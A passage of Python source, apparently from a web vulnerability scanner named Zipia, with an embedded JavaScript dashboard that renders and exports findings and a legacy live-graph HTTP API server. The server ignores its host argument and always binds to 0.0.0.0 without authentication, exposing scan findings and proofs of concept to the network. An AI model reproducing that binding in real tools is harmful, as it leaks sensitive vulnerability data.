    APP.activeView = view;
    document.querySelectorAll('#top-tabs button').forEach(b => b.classList.toggle('active', b.getAttribute('data-view') === view));
    stage.classList.toggle('show-panel', view !== 'graph');
    ['findings','coverage','activity'].forEach(v => {
      const p = $('view-' + v);
      if (p) p.classList.toggle('active', v === view);
    });
    if (view === 'findings') { renderFindings(); loadFindings(); }
    if (view === 'coverage') loadCoverage();
    if (view === 'activity') loadActivity();
    if (view === 'graph') renderGraph();
  }
  function applyGraph(next){
    if (!next || !Array.isArray(next.nodes)) return false;
    const changed = next.revision !== state.data.revision || next.generated_at !== state.data.generated_at || JSON.stringify(next.summary || {}) !== JSON.stringify(state.data.summary || {});
    if (!changed) return false;
    state.data = next;
    renderGraph();
    if (state.selected && nodeById.has(state.selected)) {
      const n = nodeById.get(state.selected);
      const kv = { id: n.id, type: n.type, ...(n.extra || {}) };
      $('ins-kv').innerHTML = Object.keys(kv).slice(0, 10).map(k => `<dt>${esc(k)}</dt><dd>${esc(short(kv[k], 180))}</dd>`).join('');
      $('ins-json').textContent = JSON.stringify({ id: n.id, type: n.type, label: n.label, risk_tags: n.risk_tags || [], ...(n.extra || {}) }, null, 2);
    }
    return true;
  }
  async function loadGraph(){
    try { const next = await apiJson('/api/graph'); if (applyGraph(next) && APP.activeView === 'coverage') loadCoverage(); } catch (e) {}
  }
  function renderFindings(){
    const all = APP.findings || [];
    const sub = $('findings-sub');
    if (sub) sub.textContent = all.length ? `${all.length} finding(s) from the live backend API` : 'No live findings yet.';
    const host = $('findings-list');
    if (!all.length) {
      host.innerHTML = '<div class="side-card">No live findings yet.</div>';
      return;
    }
    const rank = {critical:0, high:1, medium:2, low:3, info:4};
    const sevOf = f => String(f.severity || 'info').toLowerCase();
    const first = (f, keys) => { for (const k of keys) { if (f[k] != null && f[k] !== '' && !(Array.isArray(f[k]) && !f[k].length)) return f[k]; } return null; };
    const str = v => v == null ? '' : (typeof v === 'string' ? v : JSON.stringify(v, null, 2));
    const filt = APP.sevFilter || 'all';
    const items = all.map((f, i) => ({f, i})).filter(x => filt === 'all' || sevOf(x.f) === filt)
      .sort((a, b) => (rank[sevOf(a.f)] ?? 9) - (rank[sevOf(b.f)] ?? 9));
    APP.copyStore = [];
    const copyBtn = text => { APP.copyStore.push(text); return `<button class="fcopy" data-copy="${APP.copyStore.length - 1}">Copy</button>`; };
    const code = (label, v) => { const t = str(v); return t ? `<div class="fsec"><h5>${esc(label)}${copyBtn(t)}</h5><pre class="fcode">${esc(t)}</pre></div>` : ''; };
    const text = (label, v) => { const t = str(v); return t ? `<div class="fsec"><h5>${esc(label)}</h5><p>${esc(t)}</p></div>` : ''; };
    const counts = {all: all.length};
    all.forEach(f => { counts[sevOf(f)] = (counts[sevOf(f)] || 0) + 1; });
    const chips = ['all','critical','high','medium','low','info'].filter(s => counts[s]).map(s => `<button class="fchip${filt === s ? ' on' : ''}" data-sev="${s}">${s[0].toUpperCase() + s.slice(1)} ${counts[s]}</button>`).join('');
    const known = new Set(['title','label','name','id','severity','category','type','vuln_type','confidence','url','endpoint','target','path','method','parameter','param','payload','description','summary','details','impact','steps_to_reproduce','steps','reproduction','poc','proof_of_concept','proof','curl','request','http_request','response','http_response','response_snippet','evidence','remediation','fix','recommendation','references','cwe','cvss','verified']);
    const cards = items.map(({f, i}) => {
      const sev = sevOf(f);
      const title = first(f, ['title','label','name','id']) || 'Untitled finding';
      const cat = first(f, ['category','type','vuln_type']);
      const where = first(f, ['url','endpoint','target','path']);
      const method = first(f, ['method']);
      const param = first(f, ['parameter','param']);
      const payload = first(f, ['payload']);
      const conf = first(f, ['confidence']);
      const cwe = first(f, ['cwe']), cvss = first(f, ['cvss']);
      const verified = f.verified != null ? (f.verified ? 'Yes' : 'No') : null;
      const kv = [['Severity', sev.toUpperCase()], ['Category', cat], ['Method', method], ['Endpoint', where], ['Parameter', param], ['Confidence', conf], ['CWE', cwe], ['CVSS', cvss], ['Verified', verified]]
        .filter(x => x[1] != null && x[1] !== '').map(([k, v]) => `<div class="fkv"><div class="k">${esc(k)}</div><div class="v">${esc(str(v))}</div></div>`).join('');
      let steps = first(f, ['steps_to_reproduce','steps','reproduction']);
      if (typeof steps === 'string') steps = steps.split(/\n+/).map(s => s.replace(/^\s*\d+[.)]\s*/, '')).filter(Boolean);
      const stepsHtml = Array.isArray(steps) ? `<div class="fsec"><h5>Steps to reproduce</h5><ol>${steps.map(s => `<li>${esc(str(s))}</li>`).join('')}</ol></div>` : '';
      const poc = first(f, ['poc','proof_of_concept','proof','curl']);
      const req = first(f, ['request','http_request']);
      const res = first(f, ['response','http_response','response_snippet']);
      const refs = first(f, ['references']);
      const refsHtml = Array.isArray(refs) ? `<div class="fsec"><h5>References</h5><ol>${refs.map(r => `<li>${esc(str(r))}</li>`).join('')}</ol></div>` : '';
      const extra = {}; Object.keys(f).forEach(k => { if (!known.has(k)) extra[k] = f[k]; });
      const extraHtml = Object.keys(extra).length ? code('Additional data', extra) : '';
      const body = `<div class="fgrid">${kv}</div>`
        + text('Description', first(f, ['description','summary','details']))
        + text('Impact', f.impact)
        + stepsHtml
        + code('Proof of concept', poc)
        + (payload ? code('Payload', payload) : '')
        + code('Request', req)
        + code('Response', res)
        + code('Evidence', f.evidence)
        + text('Remediation', first(f, ['remediation','fix','recommendation']))
        + refsHtml + extraHtml
        + `<div class="factions"><button class="fbtn" data-dl="${i}">Download this report (.md)</button></div>`;
      const open = APP.openF && APP.openF.has(i) ? ' open' : '';
      return `<div class="fcard${open}" data-i="${i}"><div class="fhead"><span class="sev ${esc(sev)}">${esc(sev.toUpperCase())}</span><span class="ttl">${esc(title)}</span><span class="meta">${esc(cat || '')}${conf != null ? ' | conf ' + esc(conf) : ''}</span><span class="chev">&#9656;</span></div><div class="fbody">${body}</div></div>`;
    }).join('');
    host.innerHTML = `<div class="fbar">${chips}<button class="fbtn right" data-dl="all">Download all (.md)</button></div>${cards || '<div class="side-card">No findings match this filter.</div>'}`;
  }
  function curList(){ return APP.findings || []; }
  function findingMarkdown(f){
    const str = v => v == null ? '' : (typeof v === 'string' ? v : JSON.stringify(v, null, 2));
    const first = keys => { for (const k of keys) if (f[k] != null && f[k] !== '' && !(Array.isArray(f[k]) && !f[k].length)) return f[k]; return null; };
    const fence = t => '```\n' + str(t) + '\n```';
    const out = [`## ${str(first(['title','label','name','id']) || 'Untitled finding')}`, ''];
    const meta = [['Severity', f.severity], ['Category', first(['category','type','vuln_type'])], ['Endpoint', first(['url','endpoint','target','path'])], ['Method', f.method], ['Parameter', first(['parameter','param'])], ['Confidence', f.confidence], ['CWE', f.cwe], ['CVSS', f.cvss]].filter(x => x[1] != null && x[1] !== '');
    meta.forEach(([k, v]) => out.push(`- **${k}:** ${str(v)}`));
    const sec = (t, v, asCode) => { if (v == null || v === '') return; out.push('', `### ${t}`, '', asCode ? fence(v) : (Array.isArray(v) ? v.map((x, i) => `${i + 1}. ${str(x)}`).join('\n') : str(v))); };
    sec('Description', first(['description','summary','details']));
    sec('Impact', f.impact);
    sec('Steps to reproduce', first(['steps_to_reproduce','steps','reproduction']));
    sec('Proof of concept', first(['poc','proof_of_concept','proof','curl']), true);
    sec('Payload', f.payload, true);
    sec('Request', first(['request','http_request']), true);
    sec('Response', first(['response','http_response','response_snippet']), true);
    sec('Evidence', f.evidence, true);
    sec('Remediation', first(['remediation','fix','recommendation']));
    sec('References', first(['references']));
    return out.join('\n');
  }
  function downloadText(name, text){
    const a = document.createElement('a');
    a.href = URL.createObjectURL(new Blob([text], {type: 'text/markdown'}));
    a.download = name; document.body.appendChild(a); a.click();
    setTimeout(() => { URL.revokeObjectURL(a.href); a.remove(); }, 500);
  }
  APP.openF = new Set([0]); APP.sevFilter = 'all'; APP.copyStore = [];
  document.addEventListener('click', ev => {
    const t = ev.target;
    const copy = t.closest && t.closest('[data-copy]');
    if (copy) { const txt = APP.copyStore[+copy.getAttribute('data-copy')] || ''; (navigator.clipboard ? navigator.clipboard.writeText(txt) : Promise.reject()).catch(() => { const ta = document.createElement('textarea'); ta.value = txt; document.body.appendChild(ta); ta.select(); try { document.execCommand('copy'); } catch (e) {} ta.remove(); }); copy.textContent = 'Copied'; setTimeout(() => { copy.textContent = 'Copy'; }, 1200); return; }
    const dl = t.closest && t.closest('[data-dl]');
    if (dl) { const v = dl.getAttribute('data-dl'); const list = curList(); if (!list.length) return; if (v === 'all') downloadText('zipia-findings-report.md', '# Zipia findings report\n\n' + list.map(findingMarkdown).join('\n\n---\n\n') + '\n'); else { const item = list[+v]; if (item) downloadText('finding-' + v + '.md', findingMarkdown(item)); } return; }
    const chip = t.closest && t.closest('[data-sev]');
    if (chip) { APP.sevFilter = chip.getAttribute('data-sev'); renderFindings(); return; }
    const head = t.closest && t.closest('.fhead');
    if (head) { const card = head.parentElement; const i = +card.getAttribute('data-i'); card.classList.toggle('open'); if (card.classList.contains('open')) APP.openF.add(i); else APP.openF.delete(i); }
  });
  async function loadFindings(){ try { const data = await apiJson('/api/findings'); APP.findings = (data && data.findings) || []; renderFindings(); } catch (e) {} }
  function renderCoverage(){
    const c = APP.coverage || {};
    const counts = c.counts || {};
    const summary = c.summary || {};
    const cards = [
      ['Nodes', counts.nodes != null ? counts.nodes : (state.data.nodes || []).length],
      ['Edges', counts.edges != null ? counts.edges : (state.data.edges || []).length],
      ['Findings', counts.findings != null ? counts.findings : summary.findings],
      ['Endpoints', counts.endpoints != null ? counts.endpoints : summary.endpoints],
      ['URL parameters', counts.parameters != null ? counts.parameters : summary.mapped_parameters],
      ['Identities', counts.identities != null ? counts.identities : summary.identities]
    ];
    $('coverage-cards').innerHTML = cards.map(([k, v]) => `<div class="metric-card"><div class="k">${esc(k)}</div><div class="v">${esc(v != null ? v : '-')}</div></div>`).join('');
    const rows = Object.keys(summary).filter(k => typeof summary[k] !== 'object').map(k => `<tr><th style="width:220px">${esc(k)}</th><td>${esc(summary[k])}</td></tr>`).join('');
    $('coverage-summary').innerHTML = `<table class="data-table"><thead><tr><th>Summary field</th><th>Value</th></tr></thead><tbody>${rows || '<tr><td colspan="2">No coverage data yet.</td></tr>'}</tbody></table>`;
  }
  async function loadCoverage(){ try { APP.coverage = await apiJson('/api/coverage'); renderCoverage(); } catch (e) {} }
  function renderActivity(){
    const items = APP.activity || [];
    if (!items.length) { $('activity-list').innerHTML = '<div class="side-card">No activity yet.</div>'; return; }
    $('activity-list').innerHTML = items.map(it => `<div class="activity-item"><span class="when">${esc(it.time || '')}</span><span class="kind">${esc(it.kind || 'info')}</span><span>${esc(it.message || '')}</span></div>`).join('');
  }
  async function loadActivity(){ try { const data = await apiJson('/api/activity'); APP.activity = (data && data.activity) || []; renderActivity(); } catch (e) {} }
  document.querySelectorAll('#top-tabs button').forEach(b => b.addEventListener('click', () => setView(b.getAttribute('data-view'))));
  async function initBackend(){
    if (!location.protocol.startsWith('http')) return;
    await loadGraph();
    await loadFindings();
    await loadActivity();
    if (typeof EventSource !== 'undefined') {
      try {
        const es = new EventSource('/api/events');
        es.onopen = () => { const l = $('live-label'); if (l) l.textContent = 'LIVE'; };
        es.onerror = () => { const l = $('live-label'); if (l) l.textContent = 'RECONNECT'; };
        es.onmessage = ev => {
          let msg = {}; try { msg = JSON.parse(ev.data || '{}'); } catch (e) {}
          if (msg.kind === 'activity') { loadActivity(); }
          else { loadGraph(); loadActivity(); if (APP.activeView === 'findings') loadFindings(); if (APP.activeView === 'coverage') loadCoverage(); }
        };
      } catch (e) {}
    }
  }
  renderGraph();
  fit();
  requestAnimationFrame(() => { if (!state.userInteracted && layout.width) fit(); });
  window.addEventListener('load', () => { if (!state.userInteracted && layout.width) fit(); });
  initBackend();
})();
</script>
</body>
</html>
"""
    return (
        template.replace("__TARGET__", safe_target)
        .replace("__VERSION__", safe_version)
        .replace("__GENERATED__", safe_time)
        .replace("__GRAPH_DATA__", data_json)
    )



def _legacy_start_graph_server(
    output_dir: str,
    host: str = "0.0.0.0",
    port: int = 0,
    *,
    target_url: str = "",
    version: str = "",
    graph: Optional[Dict[str, Any]] = None,
) -> Dict[str, Any]:
    """Run a full-stack live graph server bound to 0.0.0.0 (all interfaces).

    Backend API:
      GET /graph.html          full-stack interactive app
      GET /api/graph           current graph state (used by the app via SSE)
      GET /api/findings        current findings list
      GET /api/coverage        coverage + graph composition
      GET /api/activity        server-side event timeline
      GET /api/node/<id>       node details + connected edges
      GET /api/events          Server-Sent Events stream (real-time push)
      GET /api/health          health + revision
    """
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
    from urllib.parse import unquote as _unquote
    import time as _time

    root = os.path.abspath(output_dir)
    lock = threading.RLock()
    cond = threading.Condition(lock)
    started_at = _time.strftime("%Y-%m-%dT%H:%M:%SZ", _time.gmtime())
    state: Dict[str, Any] = {
        "graph": graph or {},
        "revision": 0,
        "seq": 0,
        "last_kind": "graph",
        "generated_at": started_at,
        "target": target_url,
        "version": version,
        "events": [],
        "event_counter": 0,
    }

    def _event_locked(message: str, kind: str = "info") -> Dict[str, Any]:
        state["event_counter"] += 1
        event = {
            "id": state["event_counter"],
            "time": _time.strftime("%H:%M:%S", _time.gmtime()),
            "kind": kind,
            "message": str(message)[:400],
            "revision": state["revision"],
        }
        state["events"].append(event)
        if len(state["events"]) > 250:
            state["events"] = state["events"][-250:]
        return event

    def _ui_locked() -> Dict[str, Any]:
        return graph_ui_payload(
            state["graph"],
            target_url=state["target"],
            version=state["version"],
            generated_at=state["generated_at"],
            live=True,
            revision=state["revision"],
        )

    def _raw_nodes_locked() -> List[Dict[str, Any]]:
        nodes = state["graph"].get("nodes") if isinstance(state["graph"], dict) else []
        if isinstance(nodes, dict):
            return [n for n in nodes.values() if isinstance(n, dict)]
        return [n for n in nodes or [] if isinstance(n, dict)]

    def _raw_edges_locked() -> List[Dict[str, Any]]:
        edges = state["graph"].get("edges") if isinstance(state["graph"], dict) else []
        return [e for e in edges or [] if isinstance(e, dict)]

    def publish(new_graph: Optional[Dict[str, Any]] = None, message: str = "") -> Dict[str, Any]:
        with cond:
            if isinstance(new_graph, dict):
                state["graph"] = new_graph
            state["revision"] += 1
            state["seq"] += 1
            state["last_kind"] = "graph"
            state["generated_at"] = _time.strftime("%Y-%m-%dT%H:%M:%SZ", _time.gmtime())
            ui = _ui_locked()
            nodes = ui.get("nodes") or []
            edges = ui.get("edges") or []
            findings = sum(1 for n in nodes if n.get("type") == "finding")
            text = message or f"Graph updated: {len(nodes)} nodes, {len(edges)} edges, {findings} findings"
            _event_locked(text, "graph")
            cond.notify_all()
            return ui

    def activity(message: str, kind: str = "info") -> Dict[str, Any]:
        with cond:
            event = _event_locked(message, kind)
            state["seq"] += 1
            state["last_kind"] = "activity"
            cond.notify_all()
            return dict(event)

    _event_locked(
        f"Graph server started for {target_url or 'target'} ({version or 'zipia'})",
        "server",
    )

    class _GraphHandler(BaseHTTPRequestHandler):
        protocol_version = "HTTP/1.1"

        def log_message(self, fmt: str, *args: Any) -> None:
            return

        def _send_bytes(self, status: int, content_type: str, body: bytes, extra_headers: Optional[Dict[str, str]] = None) -> None:
            self.send_response(status)
            self.send_header("Content-Type", content_type)
            self.send_header("Content-Length", str(len(body)))
            self.send_header("Cache-Control", "no-store, max-age=0")
            self.send_header("X-Content-Type-Options", "nosniff")
            for k, v in (extra_headers or {}).items():
                self.send_header(k, v)
            self.end_headers()
            self.wfile.write(body)

        def _send_json(self, obj: Any, status: int = 200) -> None:
            body = json.dumps(obj, ensure_ascii=False).encode("utf-8")
            self._send_bytes(status, "application/json; charset=utf-8", body)

        def _serve_events(self) -> None:
            self.send_response(200)
            self.send_header("Content-Type", "text/event-stream; charset=utf-8")
            self.send_header("Cache-Control", "no-store")
            self.send_header("Connection", "keep-alive")
            self.send_header("X-Accel-Buffering", "no")
            self.end_headers()
            try:
                self.wfile.write(b"retry: 1000\n\n")
                self.wfile.flush()
                last_seq = -1
                while True:
                    with cond:
                        if state["seq"] == last_seq:
                            cond.wait(timeout=15.0)
                        seq = state["seq"]
                        rev = state["revision"]
                        kind = state["last_kind"]
                        changed = seq != last_seq
                    if changed:
                        last_seq = seq
                        payload = json.dumps({"seq": seq, "revision": rev, "kind": kind})
                        self.wfile.write(f"data: {payload}\n\n".encode("utf-8"))
                    else:
                        self.wfile.write(b": keepalive\n\n")
                    self.wfile.flush()
            except (BrokenPipeError, ConnectionResetError, TimeoutError, OSError):
                return

        def do_GET(self) -> None:
            path = self.path.split("?", 1)[0]
            if path in ("/", "/graph.html"):
                with cond:
                    graph_snapshot = state["graph"]
                    generated_at = state["generated_at"]
                    revision = state["revision"]
                html_text = build_graph_html(
                    graph_snapshot,
                    target_url=target_url,
                    version=version,
                    generated_at=generated_at,
                    live=True,
                    revision=revision,
                )
                try:
                    self._send_bytes(200, "text/html; charset=utf-8", html_text.encode("utf-8"))
                except (BrokenPipeError, ConnectionResetError, OSError):
                    pass
                return
            if path == "/api/graph":
                with cond:
                    data = _ui_locked()
                self._send_json(data)
                return
            if path == "/api/findings":
                with cond:
                    nodes = _raw_nodes_locked()
                severity_order = {"critical": 0, "high": 1, "medium": 2, "low": 3, "info": 4}
                findings = []
                for n in nodes:
                    if str(n.get("type") or n.get("kind") or "") != "finding":
                        continue
                    d = n.get("data") if isinstance(n.get("data"), dict) else {}
                    def pick(*keys: str) -> Any:
                        for k in keys:
                            v = n.get(k)
                            if v not in (None, "", [], {}):
                                return v
                            v = d.get(k)
                            if v not in (None, "", [], {}):
                                return v
                        return None

                    sev = str(pick("severity") or "info").lower()
                    poc_raw = pick("poc") or {}
                    if isinstance(poc_raw, dict):
                        poc_text = str(poc_raw.get("curl") or "")
                        steps = list(poc_raw.get("steps") or [])
                        http_req = str(poc_raw.get("http_request") or "")
                        resp_text = str(poc_raw.get("response_snippet") or "")
                    else:
                        poc_text = str(poc_raw or "")
                        steps = []
                        http_req = ""
                        resp_text = ""
                    findings.append(
                        {
                            "id": str(n.get("id") or ""),
                            "title": str(pick("title") or n.get("label") or ""),
                            "severity": sev,
                            "category": str(pick("category") or ""),
                            "payload": str(pick("payload") or ""),
                            "evidence": str(pick("evidence") or pick("summary") or ""),
                            "confidence": pick("confidence"),
                            "payload_short": str(pick("payload") or "")[:120],
                            "verified": bool(pick("verified")),
                            "url": str(pick("url") or pick("endpoint") or ""),
                            "method": str(pick("method") or ""),
                            "parameter": str(pick("param") or pick("parameter") or ""),
                            "poc": poc_text,
                            "steps_to_reproduce": steps,
                            "request": http_req,
                            "response": resp_text,
                        }
                    )
                findings.sort(key=lambda f: (severity_order.get(f["severity"], 9), f["title"]))
                self._send_json({"findings": findings, "count": len(findings)})
                return
            if path == "/api/coverage":
                with cond:
                    nodes = _raw_nodes_locked()
                    edges = _raw_edges_locked()
                    summary = dict((state["graph"].get("summary") or {}) if isinstance(state["graph"], dict) else {})
                    revision = state["revision"]
                    generated_at = state["generated_at"]
                node_types: Dict[str, int] = {}
                for n in nodes:
                    t = str(n.get("type") or "node")
                    node_types[t] = node_types.get(t, 0) + 1
                edge_types: Dict[str, int] = {}
                for e in edges:
                    t = str(e.get("type") or "edge")
                    edge_types[t] = edge_types.get(t, 0) + 1
                counts = {
                    "nodes": len(nodes),
                    "edges": len(edges),
                    "findings": node_types.get("finding", 0),
                    "endpoints": node_types.get("endpoint", 0),
                    "parameters": node_types.get("parameter", 0),
                    "identities": node_types.get("identity", 0),
                    "resources": node_types.get("resource", 0),
                    "responses": node_types.get("response", 0),
                }
                self._send_json(
                    {
                        "counts": counts,
                        "node_types": node_types,
                        "edge_types": edge_types,
                        "summary": summary,
                        "target": target_url,
                        "version": version,
                        "generated_at": generated_at,
                        "revision": revision,
                    }
                )
                return
            if path == "/api/activity":
                with cond:
                    events = list(state["events"])
                events.reverse()
                self._send_json({"activity": events, "revision": state["revision"]})
                return
            if path.startswith("/api/node/"):
                node_id = _unquote(path[len("/api/node/") :])
                with cond:
                    nodes = _raw_nodes_locked()
                    edges = _raw_edges_locked()
                    node = next((n for n in nodes if str(n.get("id") or "") == node_id), None)
                    related = [e for e in edges if str(e.get("from")) == node_id or str(e.get("to")) == node_id]
                if node is None:
                    self._send_json({"error": "node not found"}, status=404)
                    return
                self._send_json({"node": node, "edges": related})
                return
            if path == "/api/events":
                self._serve_events()
                return
            if path == "/api/health":
                with cond:
                    data = {
                        "status": "ok",
                        "revision": state["revision"],
                        "seq": state["seq"],
                        "target": target_url,
                        "version": version,
                        "started_at": started_at,
                    }
                self._send_json(data)
                return
            # Only the graph app and its API are exposed (no file/directory listing).
            self._send_bytes(404, "text/plain; charset=utf-8", b"not found")

    bind_host = "0.0.0.0"
    server = ThreadingHTTPServer((bind_host, int(port)), _GraphHandler)
    server.daemon_threads = True
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    actual_port = int(server.server_address[1])
    return {
        "server": server,
        "thread": thread,
        "host": bind_host,
        "port": actual_port,
        "url": f"http://0.0.0.0:{actual_port}/graph.html",
        "local_url": f"http://127.0.0.1:{actual_port}/graph.html",
        "publish": publish,
        "activity": activity,
        "state": state,
    }


# v7 full-stack workspace UI/backend (new module zipia_web.py is canonical).
# Rebind the public names after the legacy embedded implementation so all
# existing imports/call sites automatically use the new live workspace.
from zipia_web import (  # noqa: E402
    build_graph_html as _zipia_web_build_graph_html,
    graph_ui_payload as _zipia_web_graph_ui_payload,
    start_graph_server as _zipia_web_start_graph_server,
)

build_graph_html = _zipia_web_build_graph_html
graph_ui_payload = _zipia_web_graph_ui_payload
start_graph_server = _zipia_web_start_graph_server
